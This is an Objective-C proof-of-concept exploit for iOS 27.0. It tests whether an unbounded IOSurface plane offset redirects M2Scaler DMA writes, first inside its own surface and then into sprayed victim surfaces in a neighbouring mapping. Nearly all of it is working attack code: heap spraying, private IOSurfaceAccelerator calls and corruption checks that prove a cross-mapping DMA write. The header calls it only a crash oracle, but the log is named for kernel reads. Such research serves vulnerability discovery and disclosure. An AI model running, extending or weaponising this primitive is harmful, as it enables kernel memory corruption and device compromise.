// poc_m2s_offset_jump.m
//
// Device-side experiment (arm64e, iOS 27.0):
// does IOSurfacePlaneOffset move the DMA start address of an M2Scaler
// transform, and can the displaced DMA land in a sprayed victim surface?
//
// Static background (static analysis; behaviour verified on device):
//   programmed plane base = DVA(surface mapping) + IOSurface::getPlaneOffset(plane)
//   stored at plane table +0xa8 -> configureBaseAddresses -> MSR 0x218/0x21c (SRC),
//   0x390/0x394 (DST). The offset is unbounded on this path (vmethod_65 bounds
//   only tile grid and width/height; zeroFill is skipped unless request option
//   bit 30 is set - the framework transfer does not set it).
//
// STAGE A (safe): DST = type-3/af-5 64x16, planeOffset 0x100000, TOP alloc 4MiB.
//   Fill the whole DST allocation with 0xA5, run ONE transform with a normal
//   pitch SRC, then diff. If the changed bytes start at mapping+0x100000 the
//   offset moved the DMA start (PROVEN on device, no fault).
//
// STAGE B (risky, run only after stage A succeeds, ONE transform):
//   DST = same plane, planeOffset 0x100000, alloc 64KiB. Spray NV victim
//   surfaces of 1MiB each (top-level alloc) after our mapping, marker-filled
//   page-wise. If the offset DMA lands in the run, a victim's markers change.
//   A guard-page hit panics; the log is fsynced before the call.
//
// Crash oracle only: no payload, no kread/kwrite, no leak, no persistence.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <signal.h>
#import <stdarg.h>
#import <stdint.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <errno.h>
#import <unistd.h>
#import <fcntl.h>
#import <dlfcn.h>

typedef struct __IOSurface *IOSurfaceRef;

typedef IOSurfaceRef (*ios_create_t)(CFDictionaryRef);
typedef uint32_t     (*ios_get_id_t)(IOSurfaceRef);
typedef size_t       (*ios_get_w_t)(IOSurfaceRef);
typedef size_t       (*ios_get_h_t)(IOSurfaceRef);
typedef size_t       (*ios_get_bpr_t)(IOSurfaceRef);
typedef size_t       (*ios_get_alloc_t)(IOSurfaceRef);
typedef size_t       (*ios_get_planes_t)(IOSurfaceRef);
typedef size_t       (*ios_get_plane_size_t)(IOSurfaceRef, size_t);
typedef size_t       (*ios_get_plane_off_t)(IOSurfaceRef, size_t);
typedef void *       (*ios_get_base_t)(IOSurfaceRef);
typedef void *       (*ios_get_base_plane_t)(IOSurfaceRef, size_t);
typedef uint32_t     (*ios_plane_u32_t)(IOSurfaceRef, size_t);
typedef bool         (*ios_needs_bind_t)(IOSurfaceRef);
typedef kern_return_t (*ios_bind_accel_t)(IOSurfaceRef, uint32_t, uint32_t);
typedef kern_return_t (*ios_lock_t)(IOSurfaceRef, uint32_t, void *);
typedef kern_return_t (*ios_unlock_t)(IOSurfaceRef, uint32_t, void *);

typedef struct __IOSurfaceAccelerator *IOSurfaceAcceleratorRef;
typedef uint64_t (*ia_create_t)(CFAllocatorRef, CFDictionaryRef, IOSurfaceAcceleratorRef *);
typedef uint64_t (*ia_getsvc_t)(IOSurfaceAcceleratorRef, uint32_t *, uint32_t *);
typedef int32_t (*ia_transfer_t)(IOSurfaceAcceleratorRef, IOSurfaceRef, IOSurfaceRef,
                                CFDictionaryRef, uintptr_t, uintptr_t, uintptr_t);

static ios_create_t      ios_create;
static ios_get_id_t      ios_get_id;
static ios_get_w_t       ios_get_w;
static ios_get_h_t       ios_get_h;
static ios_get_bpr_t     ios_get_bpr;
static ios_get_alloc_t   ios_get_alloc;
static ios_get_planes_t  ios_get_planes;
static ios_get_plane_size_t ios_get_plane_size;
static ios_get_plane_off_t  ios_get_plane_off;
static ios_get_base_t    ios_get_base;
static ios_get_base_plane_t ios_get_base_plane;
static ios_plane_u32_t   ios_get_comp_type;
static ios_plane_u32_t   ios_get_addr_fmt;
static ios_plane_u32_t   ios_get_wict;
static ios_plane_u32_t   ios_get_hict;
static ios_plane_u32_t   ios_get_bptd;
static ios_plane_u32_t   ios_get_bprtd;
static ios_needs_bind_t  ios_needs_bind;
static ios_bind_accel_t  ios_bind_accel;
static ios_lock_t        ios_lock;
static ios_unlock_t      ios_unlock;

static ia_create_t ia_create;
static ia_getsvc_t ia_getsvc;
static ia_transfer_t ia_transfer;
static IOSurfaceAcceleratorRef gAcc;

#define PAGE 16384u
static int gTransforms;
static int gCap = 1;

// ---------------------------------------------------------------------------
// Logging: every line fsynced so the last one survives a panic.
// ---------------------------------------------------------------------------
static int gFD = -1;

static void logOpen(void) {
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                                   NSUserDomainMask, YES);
    if (docs.count == 0) return;
    NSString *p = [docs.firstObject stringByAppendingPathComponent:@"kread_m2s_offsetjump.log"];
    gFD = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    printf("M2S-OJ log: %s fd=%d\n", p.fileSystemRepresentation, gFD);
}

static void LOG(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    printf("%s\n", s.UTF8String);
    if (gFD < 0) return;
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    const uint8_t *b = d.bytes; size_t left = d.length;
    while (left > 0) { ssize_t n = write(gFD, b, left); if (n <= 0) break; b += n; left -= (size_t)n; }
    fsync(gFD);
}

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case KERN_SUCCESS:          return "kIOReturnSuccess";
        case kIOReturnBadArgument:  return "kIOReturnBadArgument(0xe00002c2)";
        case kIOReturnUnsupported:  return "kIOReturnUnsupported(0xe00002c7)";
        case kIOReturnNotFound:     return "kIOReturnNotFound(0xe00002f0)";
        case kIOReturnNotPermitted: return "kIOReturnNotPermitted";
        case kIOReturnNoDevice:     return "kIOReturnNoDevice";
        case 0xe00002d1:            return "kIOReturnBadMedia(0xe00002d1=validator)";
        default:                    return "other";
    }
}

static void onSignal(int sig) {
    LOG(@"M2S-OJ! SIGNAL %d (%s) -- userspace crash oracle hit, re-raising", sig, strsignal(sig));
    signal(sig, SIG_DFL); raise(sig);
}

// ---------------------------------------------------------------------------
// Dictionary helpers
// ---------------------------------------------------------------------------
static void set_num(CFMutableDictionaryRef d, CFStringRef k, int64_t v) {
    CFNumberRef n = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &v);
    CFDictionarySetValue(d, k, n);
    CFRelease(n);
}
static CFMutableDictionaryRef new_dict(void) {
    return CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
}

// ---------------------------------------------------------------------------
// type-3 / af-5 plane builder. allocOverride 0 -> planeSize+64 (natural).
// ---------------------------------------------------------------------------
static IOSurfaceRef make_plane(NSString *tag, uint32_t w, uint32_t h, uint32_t bptd,
                               uint64_t planeOffset, uint64_t allocOverride, uint64_t pitch) {
    if (!ios_create) return NULL;
    uint64_t tile = 16;
    uint64_t tilesX = (w + tile - 1) / tile;
    uint64_t tilesY = (h + tile - 1) / tile;
    uint64_t bprtd = tilesX * bptd;
    uint64_t bprh = tilesX * 8;
    uint64_t dataRegion = tilesY * bprtd;
    uint64_t hdrRegion = ((tilesY * bprh) + 127) & ~127ull;
    uint64_t planeSize = dataRegion + hdrRegion;
    uint64_t alloc = allocOverride ? allocOverride : (planeSize + 64);

    CFMutableDictionaryRef p = new_dict();
    set_num(p, CFSTR("IOSurfaceAllocSize"), (int64_t)alloc);
    set_num(p, CFSTR("IOSurfaceElementHeight"), 1);
    set_num(p, CFSTR("IOSurfaceElementWidth"), 1);
    set_num(p, CFSTR("IOSurfaceHeight"), h);
    set_num(p, CFSTR("IOSurfacePixelFormat"), 'BGRA');
    set_num(p, CFSTR("IOSurfacePixelSizeCastingAllowed"), 1);
    set_num(p, CFSTR("IOSurfaceSubsampling"), 1);
    set_num(p, CFSTR("IOSurfaceWidth"), w);

    CFMutableDictionaryRef pl = new_dict();
    set_num(pl, CFSTR("IOSurfaceAddressFormat"), 5);
    set_num(pl, CFSTR("IOSurfacePlaneBase"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneBitsPerElement"), 32);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerCompressedTileHeader"), 8);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerElement"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups"), bprh);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerTileData"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileDataRegionOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeaderRegionOffset"), dataRegion);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressionType"), 3);
    set_num(pl, CFSTR("IOSurfacePlaneElementHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneElementWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneHeight"), h);
    set_num(pl, CFSTR("IOSurfacePlaneHeightInCompressedTiles"), tilesY);
    set_num(pl, CFSTR("IOSurfacePlaneHorizontalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneOffset"), (int64_t)planeOffset);
    set_num(pl, CFSTR("IOSurfacePlaneSize"), planeSize);
    set_num(pl, CFSTR("IOSurfacePlaneVerticalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneWidth"), w);
    set_num(pl, CFSTR("IOSurfacePlaneWidthInCompressedTiles"), tilesX);
    if (pitch) set_num(pl, CFSTR("IOSurfacePlaneBytesPerRow"), (int64_t)pitch);

    const void *one = pl;
    CFArrayRef arr = CFArrayCreate(kCFAllocatorDefault, &one, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(p, CFSTR("IOSurfacePlaneInfo"), arr);
    CFRelease(arr); CFRelease(pl);

    errno = 0;
    IOSurfaceRef s = ios_create(p);
    LOG(@"M2S-OJ make %@ w=%u h=%u bptd=%u planeOff=0x%llx pitch=%llu planeSize=%llu alloc=%llu -> %s errno=%d",
        tag, w, h, bptd, (unsigned long long)planeOffset, (unsigned long long)pitch,
        (unsigned long long)planeSize, (unsigned long long)alloc, s ? "OK" : "NULL", errno);
    CFRelease(p);
    return s;
}

static void describe(NSString *tag, IOSurfaceRef s) {
    if (!s) { LOG(@"M2S-OJ %@ surface=NULL", tag); return; }
    size_t n = ios_get_planes ? ios_get_planes(s) : 0;
    void *base = ios_get_base ? ios_get_base(s) : NULL;
    LOG(@"M2S-OJ %@ id=%u %zux%zu bpr=%zu alloc=0x%zx planes=%zu base=%p",
        tag, ios_get_id ? ios_get_id(s) : 0,
        ios_get_w ? ios_get_w(s) : 0, ios_get_h ? ios_get_h(s) : 0,
        ios_get_bpr ? ios_get_bpr(s) : 0, ios_get_alloc ? ios_get_alloc(s) : 0, n, base);
    for (size_t i = 0; i < n && i < 2; i++) {
        void *pb = ios_get_base_plane ? ios_get_base_plane(s, i) : NULL;
        LOG(@"M2S-OJ %@ plane[%zu] off=0x%zx size=0x%zx ct=%u af=%u tiles=%ux%u bptd=%u bprtd=%u basePlane=%p delta=%lld",
            tag, i,
            ios_get_plane_off ? ios_get_plane_off(s, i) : 0,
            ios_get_plane_size ? ios_get_plane_size(s, i) : 0,
            ios_get_comp_type ? ios_get_comp_type(s, i) : 0xffffffffu,
            ios_get_addr_fmt ? ios_get_addr_fmt(s, i) : 0xffffffffu,
            ios_get_wict ? ios_get_wict(s, i) : 0xffffffffu,
            ios_get_hict ? ios_get_hict(s, i) : 0xffffffffu,
            ios_get_bptd ? ios_get_bptd(s, i) : 0xffffffffu,
            ios_get_bprtd ? ios_get_bprtd(s, i) : 0xffffffffu,
            pb, (pb && base) ? (long long)((uint8_t *)pb - (uint8_t *)base) : -1LL);
    }
}

static void bind_surface(IOSurfaceRef s) {
    if (!s) return;
    uint32_t sid = ios_get_id ? ios_get_id(s) : 0;
    bool needs = ios_needs_bind ? ios_needs_bind(s) : false;
    LOG(@"M2S-OJ bind id=%u needsBindAccel=%d", sid, (int)needs);
    if (needs && ios_bind_accel) {
        kern_return_t kr = ios_bind_accel(s, 0, 0);
        LOG(@"M2S-OJ bind id=%u rc=0x%08x (%s)", sid, kr, kr_name(kr));
    }
}

static int32_t do_transfer(const char *cell, IOSurfaceRef src, IOSurfaceRef dst) {
    if (!ia_transfer) { LOG(@"M2S-OJ %s SKIP (no TransferSurface)", cell); return -1; }
    if (gTransforms >= gCap) { LOG(@"M2S-OJ %s SKIP (transform cap %d)", cell, gCap); return -1; }
    LOG(@"M2S-OJ-CALL %s TransferSurface(srcID=%u,dstID=%u,options=NULL) -- risky step follows",
        cell, src && ios_get_id ? ios_get_id(src) : 0, dst && ios_get_id ? ios_get_id(dst) : 0);
    gTransforms++;
    int32_t r = ia_transfer(gAcc, src, dst, NULL, 0, 0, 0);
    LOG(@"M2S-OJ %s rc=0x%08x (%s)", cell, (uint32_t)r, kr_name((kern_return_t)r));
    return r;
}

static void dump_hex(NSString *tag, const uint8_t *p, size_t n) {
    NSMutableString *m = [NSMutableString string];
    for (size_t i = 0; i < n; i++) [m appendFormat:@"%02x", p[i]];
    LOG(@"M2S-OJ %@ %@", tag, m);
}

// ===========================================================================
// STAGE A
// ===========================================================================
static uint64_t gStageAOffset = 0x100000;

static void stageA(void) {
    LOG(@"M2S-OJ-A BEGIN stage A: does the plane offset move the DMA start? (safe, 1 transform, off=0x%llx)",
        (unsigned long long)gStageAOffset);
    IOSurfaceRef src = make_plane(@"A-src", 64, 16, 1024, 0, 0, 0);
    IOSurfaceRef dst = make_plane(@"A-dst-off-alloc4M", 64, 16, 1024, gStageAOffset, 4u * 1024u * 1024u, 0);
    describe(@"A-src", src);
    describe(@"A-dst-off-alloc4M", dst);
    if (!src || !dst) { LOG(@"M2S-OJ-A REFUSE (src=%p dst=%p)", (void *)src, (void *)dst); return; }

    bind_surface(dst);
    bind_surface(src);

    size_t alloc = ios_get_alloc ? ios_get_alloc(dst) : 0;
    uint8_t *base = ios_get_base ? (uint8_t *)ios_get_base(dst) : NULL;
    uint8_t *sbase = ios_get_base ? (uint8_t *)ios_get_base(src) : NULL;
    LOG(@"M2S-OJ-A dst alloc=0x%zx base=%p srcBase=%p", alloc, base, sbase);
    if (!base || alloc < 0x200000) { LOG(@"M2S-OJ-A REFUSE (base=%p alloc=0x%zx too small for offset)", base, alloc); return; }

    // Source: solid 0xC3 across its allocation (distinct from the 0xA5 sentinel).
    if (sbase && ios_lock && ios_unlock) {
        if (ios_lock(src, 0, NULL) == KERN_SUCCESS) {
            memset(sbase, 0xC3, 4288);
            ios_unlock(src, 0, NULL);
            LOG(@"M2S-OJ-A src filled 0xC3 (4288 bytes)");
        }
    }

    // Destination: 0xA5 sentinel across the whole 4 MiB allocation.
    if (ios_lock(dst, 0, NULL) != KERN_SUCCESS) { LOG(@"M2S-OJ-A dst lock FAILED"); return; }
    memset(base, 0xA5, alloc);
    ios_unlock(dst, 0, NULL);
    LOG(@"M2S-OJ-A dst sentinel 0xA5 written over the whole 0x%zx allocation", alloc);

    uint8_t *snap = (uint8_t *)malloc(alloc);
    if (!snap) { LOG(@"M2S-OJ-A REFUSE no snapshot memory"); return; }

    do_transfer("A-offset", src, dst);

    // Poll for the asynchronous DMA: look at the 16 KiB page at 0x100000.
    size_t pollOff = (size_t)gStageAOffset;
    int changed = 0;
    for (int t = 0; t < 20 && !changed; t++) {
        sleep(1);
        if (ios_lock(dst, 0, NULL) != KERN_SUCCESS) break;
        for (size_t i = pollOff; i < pollOff + PAGE; i++) {
            if (base[i] != 0xA5) { changed = 1; break; }
        }
        ios_unlock(dst, 0, NULL);
        if (changed) LOG(@"M2S-OJ-A first change at 0x%zx seen after %d s", pollOff, t + 1);
    }
    if (!changed) LOG(@"M2S-OJ-A NO change in page 0x%zx after 20 s", pollOff);

    if (ios_lock(dst, 0, NULL) != KERN_SUCCESS) { LOG(@"M2S-OJ-A dst lock FAILED (read)"); return; }
    memcpy(snap, base, alloc);
    ios_unlock(dst, 0, NULL);

    // Full diff.
    size_t total = 0, first = (size_t)-1, last = 0;
    size_t regionA = 0, regionOff = 0, regionMid = 0, regionFar = 0;   // [0,1M) [1M,1M+32K) [..,2M) [2M,..)
    int pagesChanged = 0;
    for (size_t pg = 0; pg < alloc; pg += PAGE) {
        size_t n = 0;
        for (size_t i = pg; i < pg + PAGE && i < alloc; i++) {
            if (snap[i] != 0xA5) {
                n++; total++;
                if (first == (size_t)-1) first = i;
                last = i;
                if (i < 0x100000) regionA++;
                else if (i < 0x100000 + 0x8000) regionOff++;
                else if (i < 0x200000) regionMid++;
                else regionFar++;
            }
        }
        if (n) {
            pagesChanged++;
            if (pagesChanged <= 24) LOG(@"M2S-OJ-A changed page 0x%zx: %zu/16384 bytes", pg, n);
        }
    }
    LOG(@"M2S-OJ-A DIFF total=%zu first=0x%zx last=0x%zx pages=%d", total, first, last, pagesChanged);
    LOG(@"M2S-OJ-A REGIONS before-1M=%zu at-1M..1M+32K=%zu 1M+32K..2M=%zu past-2M=%zu",
        regionA, regionOff, regionMid, regionFar);
    if (total) {
        size_t s = first & ~0xfffull;
        dump_hex([NSString stringWithFormat:@"A page@0x%zx first 32", s], snap + s, 32);
    }
    { size_t offs[] = { 0, (size_t)gStageAOffset, 0x200000 }; for (int oi = 0; oi < 3; oi++) { size_t off = offs[oi];
        dump_hex([NSString stringWithFormat:@"A @0x%zx", off], snap + off, 16);
    } }
    LOG(@"M2S-OJ-A VERDICT %s",
        total == 0 ? "NO WRITE DETECTED (offset path not exercised / DMA elsewhere)" :
        first >= gStageAOffset ? "WRITE AT THE OFFSET -> the plane offset moved the DMA start (PROVEN on device)" :
        "WRITE AT MAPPING START -> the offset was NOT applied to the DMA start");
    free(snap);
}

// ===========================================================================
// STAGE B
// ===========================================================================
#define NV 24
#define VICTIM_ALLOC (1024u * 1024u)

static inline uint8_t vext(size_t v, size_t p, size_t i) {
    return (uint8_t)(0x51 ^ ((v * 0x11) & 0xff) ^ ((p * 0x07) & 0xff) ^ (i & 0xff));
}

static void stageB(void) {
    LOG(@"M2S-OJ-B BEGIN stage B: offset DMA into a sprayed victim run (RISKY, 1 transform)");
    IOSurfaceRef dst = make_plane(@"B-dst-off1M-alloc64K", 64, 16, 1024, 0x100000, 0x10000, 0);
    IOSurfaceRef src = make_plane(@"B-src", 64, 16, 1024, 0, 0, 0);
    IOSurfaceRef vic[NV];
    for (int i = 0; i < NV; i++) {
        char tag[64];
        snprintf(tag, sizeof(tag), "B-victim-%02d", i);
        vic[i] = make_plane([NSString stringWithUTF8String:tag], 64, 16, 1024, 0, VICTIM_ALLOC, 0);
    }
    describe(@"B-dst-off1M-alloc64K", dst);
    describe(@"B-src", src);
    int alive = 0;
    for (int i = 0; i < NV; i++) if (vic[i]) alive++;
    LOG(@"M2S-OJ-B victims alive=%d/%d each alloc=0x%x", alive, NV, VICTIM_ALLOC);
    if (!dst || !src || alive < 8) { LOG(@"M2S-OJ-B REFUSE (dst=%p src=%p alive=%d)", (void *)dst, (void *)src, alive); return; }

    // Mapper-0 layout order: our DST first (low IOVA), then the victim run, then SRC.
    LOG(@"M2S-OJ-B bind order: dst, victims[0..%d), src", NV);
    bind_surface(dst);
    for (int i = 0; i < NV; i++) if (vic[i]) bind_surface(vic[i]);
    bind_surface(src);

    // DST sentinel: if the offset were ignored the write would show up here at 0.
    uint8_t *dbase = ios_get_base ? (uint8_t *)ios_get_base(dst) : NULL;
    if (dbase && ios_lock && ios_lock(dst, 0, NULL) == KERN_SUCCESS) {
        memset(dbase, 0xA5, 0x10000);
        ios_unlock(dst, 0, NULL);
        LOG(@"M2S-OJ-B dst sentinel 0xA5 over 0x10000");
    }

    // Victim markers, page-wise, deterministic pattern.
    int filled = 0;
    for (int v = 0; v < NV; v++) {
        if (!vic[v] || !ios_get_base || !ios_lock) continue;
        if (ios_lock(vic[v], 0, NULL) != KERN_SUCCESS) { LOG(@"M2S-OJ-B victim %d lock FAILED", v); continue; }
        uint8_t *b = (uint8_t *)ios_get_base(vic[v]);
        if (b) {
            for (size_t p = 0; p < VICTIM_ALLOC / PAGE; p++)
                for (size_t i = 0; i < PAGE; i++)
                    b[p * PAGE + i] = vext((size_t)v, p, i);
            filled++;
        }
        ios_unlock(vic[v], 0, NULL);
    }
    LOG(@"M2S-OJ-B victims filled=%d", filled);

    do_transfer("B-offset-0x100000-into-run", src, dst);
    sleep(5);

    // Check the victims: any mismatch against the expected pattern = a DMA write.
    int hits = 0;
    for (int v = 0; v < NV; v++) {
        if (!vic[v] || !ios_get_base || !ios_lock) continue;
        if (ios_lock(vic[v], 0, NULL) != KERN_SUCCESS) continue;
        uint8_t *b = (uint8_t *)ios_get_base(vic[v]);
        size_t mism = 0, firstOff = (size_t)-1, pages = 0;
        uint8_t before = 0, after = 0;
        if (b) {
            for (size_t p = 0; p < VICTIM_ALLOC / PAGE; p++) {
                size_t pm = 0;
                for (size_t i = 0; i < PAGE; i++) {
                    uint8_t e = vext((size_t)v, p, i);
                    if (b[p * PAGE + i] != e) {
                        if (firstOff == (size_t)-1) { firstOff = p * PAGE + i; before = e; after = b[p * PAGE + i]; }
                        pm++; mism++;
                    }
                }
                if (pm) pages++;
            }
        }
        ios_unlock(vic[v], 0, NULL);
        if (mism) {
            hits++;
            LOG(@"M2S-OJ-B VICTIM %d CHANGED mism=%zu pages=%zu first=0x%zx expect=%02x got=%02x",
                v, mism, pages, firstOff, before, after);
        } else {
            LOG(@"M2S-OJ-B victim %d UNCHANGED (0x%x bytes verified)", v, VICTIM_ALLOC);
        }
    }
    if (dbase && ios_lock && ios_lock(dst, 0, NULL) == KERN_SUCCESS) {
        size_t n = 0, first = (size_t)-1;
        for (size_t i = 0; i < 0x10000; i++) if (dbase[i] != 0xA5) { n++; if (first == (size_t)-1) first = i; }
        ios_unlock(dst, 0, NULL);
        LOG(@"M2S-OJ-B dst own-mapping changed=%zu first=0x%zx (offset %s)", n, first,
            n ? "ignored?!" : "applied (nothing at the mapping start)");
    }
    LOG(@"M2S-OJ-B VERDICT %s", hits ? "VICTIM RUN WRITTEN -> cross-mapping DMA write PROVEN"
                                      : "no victim changed (offset landed in a guard/foreign mapping, or DMA aborted)");
}

int main(int argc, char **argv) {
    @autoreleasepool {
        const char *stage = "stageA";
        for (int i = 1; i < argc; i++) {
            if (argv[i] && strncmp(argv[i], "stage", 5) == 0) stage = argv[i];
            if (argv[i] && strncmp(argv[i], "off=", 4) == 0) gStageAOffset = strtoull(argv[i] + 4, NULL, 0);
        }
        logOpen();
        signal(SIGSEGV, onSignal); signal(SIGBUS, onSignal);
        signal(SIGILL, onSignal);  signal(SIGABRT, onSignal);

        LOG(@"M2S-OJ-BEGIN stage=%s device iOS 27.0", stage);
        LOG(@"M2S-OJ-NOTE plane base = mapping DVA + getPlaneOffset (static analysis)");

        void *ios = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW | RTLD_LOCAL);
        if (!ios) ios = RTLD_DEFAULT;
        void *ia = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
                          RTLD_NOW | RTLD_LOCAL);
        if (!ia) ia = RTLD_DEFAULT;
#define SYM(h, v, n) do { (v) = (typeof(v))dlsym(h, n); if (!(v)) (v) = (typeof(v))dlsym(RTLD_DEFAULT, n); } while (0)
        SYM(ios, ios_create,        "IOSurfaceCreate");
        SYM(ios, ios_get_id,        "IOSurfaceGetID");
        SYM(ios, ios_get_w,         "IOSurfaceGetWidth");
        SYM(ios, ios_get_h,         "IOSurfaceGetHeight");
        SYM(ios, ios_get_bpr,       "IOSurfaceGetBytesPerRow");
        SYM(ios, ios_get_alloc,     "IOSurfaceGetAllocSize");
        SYM(ios, ios_get_planes,    "IOSurfaceGetPlaneCount");
        SYM(ios, ios_get_plane_size,"IOSurfaceGetPlaneSize");
        SYM(ios, ios_get_plane_off, "IOSurfaceGetPlaneOffset");
        SYM(ios, ios_get_base,      "IOSurfaceGetBaseAddress");
        SYM(ios, ios_get_base_plane,"IOSurfaceGetBaseAddressOfPlane");
        SYM(ios, ios_get_comp_type, "IOSurfaceGetCompressionTypeOfPlane");
        SYM(ios, ios_get_addr_fmt,  "IOSurfaceGetAddressFormatOfPlane");
        SYM(ios, ios_get_wict,      "IOSurfaceGetWidthInCompressedTilesOfPlane");
        SYM(ios, ios_get_hict,      "IOSurfaceGetHeightInCompressedTilesOfPlane");
        SYM(ios, ios_get_bptd,      "IOSurfaceGetBytesPerTileDataOfPlane");
        SYM(ios, ios_get_bprtd,     "IOSurfaceGetBytesPerRowOfTileDataOfPlane");
        SYM(ios, ios_needs_bind,    "IOSurfaceNeedsBindAccel");
        SYM(ios, ios_bind_accel,    "IOSurfaceBindAccel");
        SYM(ios, ios_lock,          "IOSurfaceLock");
        SYM(ios, ios_unlock,        "IOSurfaceUnlock");
        SYM(ia,  ia_create,         "IOSurfaceAcceleratorCreate");
        SYM(ia,  ia_getsvc,         "IOSurfaceAcceleratorGetServiceObject");
        SYM(ia,  ia_transfer,       "IOSurfaceAcceleratorTransferSurface");
#undef SYM

        LOG(@"M2S-OJ syms create=%p base=%p basePlane=%p lock=%p transfer=%p",
            (void *)ios_create, (void *)ios_get_base, (void *)ios_get_base_plane,
            (void *)ios_lock, (void *)ia_transfer);
        if (!ios_create || !ia_create) { LOG(@"M2S-OJ REFUSE missing symbols"); return 3; }
        gAcc = NULL;
        uint64_t rc = ia_create(kCFAllocatorDefault, NULL, &gAcc);
        LOG(@"M2S-OJ accel create rc=0x%08llx acc=%p", (unsigned long long)rc, (void *)gAcc);
        if (!gAcc) { LOG(@"M2S-OJ REFUSE no accelerator"); return 3; }
        if (ia_getsvc) {
            uint32_t svc = 0, conn = 0;
            uint64_t g = ia_getsvc(gAcc, &svc, &conn);
            LOG(@"M2S-OJ GetServiceObject rc=0x%08llx service=0x%x conn=0x%x",
                (unsigned long long)g, svc, conn);
        }

        if (strcmp(stage, "stageB") == 0) stageB();
        else stageA();

        LOG(@"M2S-OJ-END transforms=%d (cap %d)", gTransforms, gCap);
        if (gAcc) CFRelease((CFTypeRef)gAcc);
    }
    return 0;
}
